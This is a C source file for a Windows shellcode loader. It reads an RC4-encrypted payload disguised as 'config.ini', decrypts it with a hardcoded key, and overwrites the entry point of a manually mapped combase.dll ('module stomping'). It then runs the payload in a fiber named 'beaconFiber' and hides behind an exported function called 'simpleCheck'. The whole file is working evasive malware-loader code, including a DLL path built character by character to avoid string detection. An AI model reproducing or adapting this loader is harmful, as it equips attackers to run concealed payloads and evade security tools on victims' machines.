#include <Windows.h>
#include <stdio.h>
#include "rc4.h"

#define STATUS_SUCCESS	    0x00000000

BOOL LoadDllFile(IN LPCSTR szDllFilePath, OUT HMODULE* phModule, OUT PULONG_PTR puEntryPnt)
{
	HANDLE hFile = INVALID_HANDLE_VALUE;
	LPVOID pFileBuffer = NULL;
	LPVOID pImageBase = NULL;
	BOOL   bRet = FALSE;
	DWORD  dwFileSize = 0;
	DWORD  dwBytesRead = 0;

	PIMAGE_DOS_HEADER pDosHeader = NULL;
	PIMAGE_NT_HEADERS pNtHeaders = NULL;
	PIMAGE_SECTION_HEADER pSectionHeader = NULL;

	hFile = CreateFileA(szDllFilePath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
	if (hFile == INVALID_HANDLE_VALUE)
	{
		goto END;
	}

	dwFileSize = GetFileSize(hFile, NULL);
	if (dwFileSize == INVALID_FILE_SIZE)
	{
		goto END;
	}

	pFileBuffer = VirtualAlloc(NULL, dwFileSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	if (!pFileBuffer)
	{
		goto END;
	}

	if (!ReadFile(hFile, pFileBuffer, dwFileSize, &dwBytesRead, NULL) || dwBytesRead != dwFileSize)
	{
		goto END;
	}

	pDosHeader = (PIMAGE_DOS_HEADER)pFileBuffer;
	if (pDosHeader->e_magic != IMAGE_DOS_SIGNATURE)
	{
		goto END;
	}

	pNtHeaders = (PIMAGE_NT_HEADERS)((BYTE*)pFileBuffer + pDosHeader->e_lfanew);
	if (pNtHeaders->Signature != IMAGE_NT_SIGNATURE)
	{
		goto END;
	}

	pImageBase = VirtualAlloc(NULL, pNtHeaders->OptionalHeader.SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	if (!pImageBase)
	{
		goto END;
	}

	memcpy(pImageBase, pFileBuffer, pNtHeaders->OptionalHeader.SizeOfHeaders);

	pSectionHeader = IMAGE_FIRST_SECTION(pNtHeaders);
	for (WORD i = 0; i < pNtHeaders->FileHeader.NumberOfSections; i++)
	{
		memcpy((BYTE*)pImageBase + pSectionHeader[i].VirtualAddress,
			(BYTE*)pFileBuffer + pSectionHeader[i].PointerToRawData,
			pSectionHeader[i].SizeOfRawData);
	}

	if (pNtHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size)
	{
		PIMAGE_BASE_RELOCATION pReloc = (PIMAGE_BASE_RELOCATION)((BYTE*)pImageBase +
			pNtHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress);

		ULONG_PTR delta = (ULONG_PTR)pImageBase - pNtHeaders->OptionalHeader.ImageBase;


		while (pReloc->SizeOfBlock)
		{
			WORD* pRelocData = (WORD*)((BYTE*)pReloc + sizeof(IMAGE_BASE_RELOCATION));
			DWORD count = (pReloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);

			for (DWORD i = 0; i < count; i++)
			{
				if (pRelocData[i] >> 12 == IMAGE_REL_BASED_HIGHLOW)
				{
					ULONG_PTR* pPatch = (ULONG_PTR*)((BYTE*)pImageBase + pReloc->VirtualAddress + (pRelocData[i] & 0xFFF));
					*pPatch += delta;
				}
			}

			pReloc = (PIMAGE_BASE_RELOCATION)((BYTE*)pReloc + pReloc->SizeOfBlock);
		}
	}

	if (pNtHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].Size)
	{
		PIMAGE_IMPORT_DESCRIPTOR pImportDesc = (PIMAGE_IMPORT_DESCRIPTOR)((BYTE*)pImageBase +
			pNtHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress);

		while (pImportDesc->Name)
		{
			LPCSTR pszDllName = (LPCSTR)((BYTE*)pImageBase + pImportDesc->Name);
			HMODULE hDll = LoadLibraryA(pszDllName);

			if (hDll)
			{
				PIMAGE_THUNK_DATA pThunk = (PIMAGE_THUNK_DATA)((BYTE*)pImageBase + pImportDesc->FirstThunk);

				if (pImportDesc->OriginalFirstThunk)
				{
					PIMAGE_THUNK_DATA pOrigThunk = (PIMAGE_THUNK_DATA)((BYTE*)pImageBase + pImportDesc->OriginalFirstThunk);

					while (pOrigThunk->u1.AddressOfData)
					{
						if (pOrigThunk->u1.Ordinal & IMAGE_ORDINAL_FLAG)
						{
							pThunk->u1.Function = (ULONG_PTR)GetProcAddress(hDll, (LPCSTR)(pOrigThunk->u1.Ordinal & 0xFFFF));
						}
						else
						{
							PIMAGE_IMPORT_BY_NAME pImport = (PIMAGE_IMPORT_BY_NAME)((BYTE*)pImageBase + pOrigThunk->u1.AddressOfData);
							pThunk->u1.Function = (ULONG_PTR)GetProcAddress(hDll, (LPCSTR)pImport->Name);
						}

						pOrigThunk++;
						pThunk++;
					}
				}
			}

			pImportDesc++;
		}
	}

	DWORD oldProtect;
	for (WORD i = 0; i < pNtHeaders->FileHeader.NumberOfSections; i++)
	{
		DWORD protect = 0;
		DWORD characteristics = pSectionHeader[i].Characteristics;

		if (characteristics & IMAGE_SCN_MEM_EXECUTE)
		{
			if (characteristics & IMAGE_SCN_MEM_WRITE)
				protect = PAGE_EXECUTE_READWRITE;
			else if (characteristics & IMAGE_SCN_MEM_READ)
				protect = PAGE_EXECUTE_READ;
			else
				protect = PAGE_EXECUTE;
		}
		else
		{
			if (characteristics & IMAGE_SCN_MEM_WRITE)
				protect = PAGE_READWRITE;
			else if (characteristics & IMAGE_SCN_MEM_READ)
				protect = PAGE_READONLY;
			else
				protect = PAGE_NOACCESS;
		}

		if (!VirtualProtect((BYTE*)pImageBase + pSectionHeader[i].VirtualAddress,
			pSectionHeader[i].Misc.VirtualSize,
			protect,
			&oldProtect))
		{
			goto END;
		}
	}

	*phModule = (HMODULE)pImageBase;
	*puEntryPnt = (ULONG_PTR)pImageBase + pNtHeaders->OptionalHeader.AddressOfEntryPoint;
	bRet = TRUE;

END:
	if (hFile != INVALID_HANDLE_VALUE)
		CloseHandle(hFile);

	return bRet;
}

BOOL VerifyInjection(IN ULONG_PTR uSacrificialModule, IN ULONG_PTR uEntryPoint, IN SIZE_T sPayloadSize)
{
	PIMAGE_NT_HEADERS		pImgNtHdrs = NULL;
	PIMAGE_SECTION_HEADER	pImgSecHdr = NULL;
	ULONG_PTR				uTextAddress = 0;
	SIZE_T					sTextSize = 0;
	SIZE_T					sTextSizeLeft = 0;

	pImgNtHdrs = (PIMAGE_NT_HEADERS)(uSacrificialModule + ((PIMAGE_DOS_HEADER)uSacrificialModule)->e_lfanew);
	if (pImgNtHdrs->Signature != IMAGE_NT_SIGNATURE)
		return FALSE;

	pImgSecHdr = IMAGE_FIRST_SECTION(pImgNtHdrs);
	for (int i = 0; i < pImgNtHdrs->FileHeader.NumberOfSections; i++)
	{

		if ((*(ULONG*)pImgSecHdr[i].Name | 0x20202020) == 'xet.')
		{
			uTextAddress = uSacrificialModule + pImgSecHdr[i].VirtualAddress;
			sTextSize = pImgSecHdr[i].Misc.VirtualSize;
			break;
		}
	}

	if (!uTextAddress || !sTextSize)
		return FALSE;

	sTextSizeLeft = sTextSize - (uEntryPoint - uTextAddress);
#ifdef _DEBUG
	printf("[i] Payload Size: %d Byte\n", (int)sPayloadSize);
	printf("[i] Available Memory (Starting From The EP): %d Byte\n", (int)sTextSizeLeft);
#endif // _DEBUG

	if (sTextSizeLeft >= sPayloadSize)
		return TRUE;

	return FALSE;
}

BOOL ModuleStomp(IN PBYTE pBuffer, IN SIZE_T sBufferSize)
{
	NTSTATUS	STATUS = STATUS_SUCCESS;
	LPVOID      mainFiber = NULL;
	HMODULE		hSacrificialModule = NULL;
	ULONG_PTR	uEntryPoint = 0;
	HANDLE		hThread = NULL;
	DWORD		dwOldProtection = 0; //combase.dll
	CHAR		szSacrificialDll[] = { 'C', ':', '\\',
					'W', 'i', 'n', 'd', 'o', 'w',
					's', '\\',
					'S', 'y', 's', 't', 'e', 'm', '3', '2',
					'\\',
					'c', 'o', 'm', 'b', 'a', 's', 'e', '.', 'd', 'l', 'l',
					'\0' };

	if (!LoadDllFile(szSacrificialDll, &hSacrificialModule, &uEntryPoint))
		return FALSE;

#ifdef _DEBUG
	printf("[*] %ws Loaded Successfully At: 0x%p \n", szSacrificialDll, (PVOID)hSacrificialModule);
	printf("[i] Entry Point: 0x%p \n", (PVOID)uEntryPoint);
#endif // DEBUG

	if (!VerifyInjection((ULONG_PTR)hSacrificialModule, uEntryPoint, sBufferSize))
		return FALSE;

	if (!VirtualProtect((LPVOID)uEntryPoint, sBufferSize, PAGE_READWRITE, &dwOldProtection))
		return FALSE;

	memcpy((void*)uEntryPoint, pBuffer, sBufferSize);

	if (!IsThreadAFiber()) {
		mainFiber = ConvertThreadToFiber(NULL);
	}
	else {
		mainFiber = GetCurrentFiber();
	}

	if (mainFiber) {
		if (!VirtualProtect((LPVOID)uEntryPoint, sBufferSize, dwOldProtection, &dwOldProtection))
		{
			return FALSE;
		}
		LPVOID beaconFiber = CreateFiber(0, (LPFIBER_START_ROUTINE)uEntryPoint, NULL);
		if (beaconFiber) {
			SwitchToFiber(beaconFiber);
			// control returns here only if shellcode returns (rare)
			DeleteFiber(beaconFiber);
		}
	}

	return TRUE;
}

BOOL ReadPayload(CHAR** buffer, PDWORD bufferSize)
{
	HANDLE hFile = NULL;
	DWORD  dwSize = 0;
	CHAR* shellcode = NULL;
	DWORD byte = 0;
	BOOL bRet = FALSE;

	hFile = CreateFileW(L"config.ini", GENERIC_READ, 0x00, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
	if (hFile == INVALID_HANDLE_VALUE)
	{
		goto END;
	}
	dwSize = GetFileSize(hFile, NULL);
	shellcode = calloc(dwSize, 1);
	if (!ReadFile(hFile, shellcode, dwSize, &byte, NULL))
	{
		goto END;
	}

	unsigned char s[256] = { 0 };
	char key[256] = { 0x8D ,0xBE ,0x5D ,0x1C ,0x78 ,0x4A ,0x19 ,0x0C ,0x7D ,0xFA ,0x06 ,0x85 ,0x90 ,0x85 ,0x58 ,0xFE };

	rc4_init(s, key, (unsigned long)strlen(key));
	rc4_crypt(s, shellcode, dwSize);

	*buffer = shellcode;
	*bufferSize = dwSize;
	bRet = TRUE;
END:
	if (hFile)
	{
		CloseHandle(hFile);
	}
	return bRet;
}

#ifdef _DEBUG
int main()
#else
//extern __declspec (dllexport) int CreateMoudle()
extern __declspec (dllexport) int simpleCheck()
#endif // _DEBUG
{
	CHAR* buffer		= NULL;
	DWORD bufferSize	= 0;

	if (!ReadPayload(&buffer, &bufferSize))
	{
		return -1;
	}
	if (!ModuleStomp((PBYTE)buffer, bufferSize))
		return -1;

	return 0;
}